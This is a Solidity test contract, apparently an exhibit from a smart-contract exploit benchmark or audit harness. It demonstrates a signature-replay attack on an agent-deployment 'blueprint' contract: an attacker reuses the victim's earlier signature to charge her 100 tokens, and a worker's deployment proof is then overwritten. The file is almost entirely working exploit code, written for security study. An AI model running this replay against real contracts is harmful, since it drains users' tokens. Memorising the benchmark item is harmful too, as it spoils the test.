// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L07_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    string constant CONFIG1 = "config-one";
    string constant CONFIG2 = "config-two";
    string constant SERVER = "app.crestal.network";
    string constant PROOF1 = "proof-one";
    string constant PROOF2 = "proof-two";

    address alice;
    address bob;
    address worker;
    bytes32 proj;
    bytes32 req;
    bytes sig1;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        bob = address(0xB0B);
        worker = address(0xBEEF);
        proj = bytes32(uint256(0x1234));

        _configure();
        _register();
        _createAgent();
        _firstUpdateWithSig();
        _secondDirectUpdate();
        _workerProof();

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replay();
        assertEq(beforeBal - mockToken.balanceOf(alice), 100e18, "replay did not charge victim");

        _workerResubmit();
        assertEq(blueprint.getDeploymentProof(req), PROOF2, "proof not overwritten");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _register() private {
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _createAgent() private {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(
            proj, "proposal", worker, "server", address(mockToken)
        );
    }

    function _firstUpdateWithSig() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CONFIG1, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        sig1 = abi.encodePacked(r, s, v);

        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG1, sig1
        );
    }

    function _secondDirectUpdate() private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), proj, req, CONFIG2
        );
    }

    function _workerProof() private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(proj, req, PROOF1);
    }

    function _replay() private {
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CONFIG1, sig1
        );
    }

    function _workerResubmit() private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(proj, req, PROOF2);
    }
}
